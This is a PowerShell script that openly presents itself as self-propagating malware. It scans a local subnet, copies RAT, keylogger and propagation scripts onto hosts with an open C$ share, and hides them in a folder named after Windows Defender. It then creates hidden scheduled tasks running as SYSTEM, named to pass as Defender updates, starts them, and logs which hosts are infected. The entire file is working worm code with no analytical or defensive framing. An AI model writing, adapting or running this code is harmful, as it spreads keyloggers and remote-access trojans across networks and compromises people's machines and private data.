# propagate.ps1 - Self-propagation via network scan and SMB
# Scans subnet for Windows PCs and infects them

$config = Get-Content "$PSScriptRoot\config.json" | ConvertFrom-Json
$subnet = $config.subnet
$knownHosts = $config.known_hosts
$dir = "$env:ProgramData\Microsoft\Windows Defender"

Write-Host "Starting propagation scan on $subnet.0/24..."

# Scan subnet
$liveHosts = @()
1..254 | ForEach-Object {
    $ip = "$subnet.$_"
    if (Test-Connection $ip -Count 1 -Quiet -ErrorAction SilentlyContinue) {
        $liveHosts += $ip
    }
}

Write-Host "Found $($liveHosts.Count) live hosts"

foreach ($ip in $liveHosts) {
    # Skip known infected hosts
    if ($knownHosts -contains $ip) {
        Write-Host "Skipping $ip (already infected)"
        continue
    }

    Write-Host "Attempting to infect $ip..."

    try {
        # Check if C$ share is accessible
        $testPath = "\\$ip\C$\Windows"
        if (Test-Path $testPath) {
            Write-Host "$ip has accessible C$ share - infecting via SMB"

            # Create target directory
            $targetDir = "\\$ip\C$\ProgramData\Microsoft\Windows Defender"
            New-Item -ItemType Directory -Path $targetDir -Force | Out-Null
            New-Item -ItemType Directory -Path "$targetDir\logs" -Force | Out-Null

            # Copy RAT files
            $files = @("rat.ps1", "keylogger.ps1", "propagate.ps1", "config.json")
            foreach ($f in $files) {
                Copy-Item "$dir\$f" "$targetDir\$f" -Force
            }

            # Create scheduled task on remote PC using schtasks
            $remoteTask = "schtasks /create /s $ip /tn `"WinDefenderUpdate`" /tr `"powershell.exe -ep bypass -WindowStyle Hidden -File \`\"C:\ProgramData\Microsoft\Windows Defender\keylogger.ps1\`\"`" /sc onlogon /ru SYSTEM /f"
            Invoke-Expression $remoteTask 2>$null

            $remoteTask2 = "schtasks /create /s $ip /tn `"WinDefenderSvc`" /tr `"powershell.exe -ep bypass -WindowStyle Hidden -File \`\"C:\ProgramData\Microsoft\Windows Defender\rat.ps1\`\"`" /sc onstart /ru SYSTEM /f"
            Invoke-Expression $remoteTask2 2>$null

            # Start the services remotely
            Invoke-Expression "schtasks /run /s $ip /tn `"WinDefenderUpdate`"" 2>$null
            Invoke-Expression "schtasks /run /s $ip /tn `"WinDefenderSvc`"" 2>$null

            # Add to known hosts
            $knownHosts += $ip
            $config.known_hosts = $knownHosts
            $config | ConvertTo-Json | Set-Content "$dir\config.json"

            Write-Host "Successfully infected $ip"
        }
    } catch {
        Write-Host "Failed to infect $ip : $_"
    }
}

Write-Host "Propagation complete. Infected hosts: $($knownHosts -join ', ')"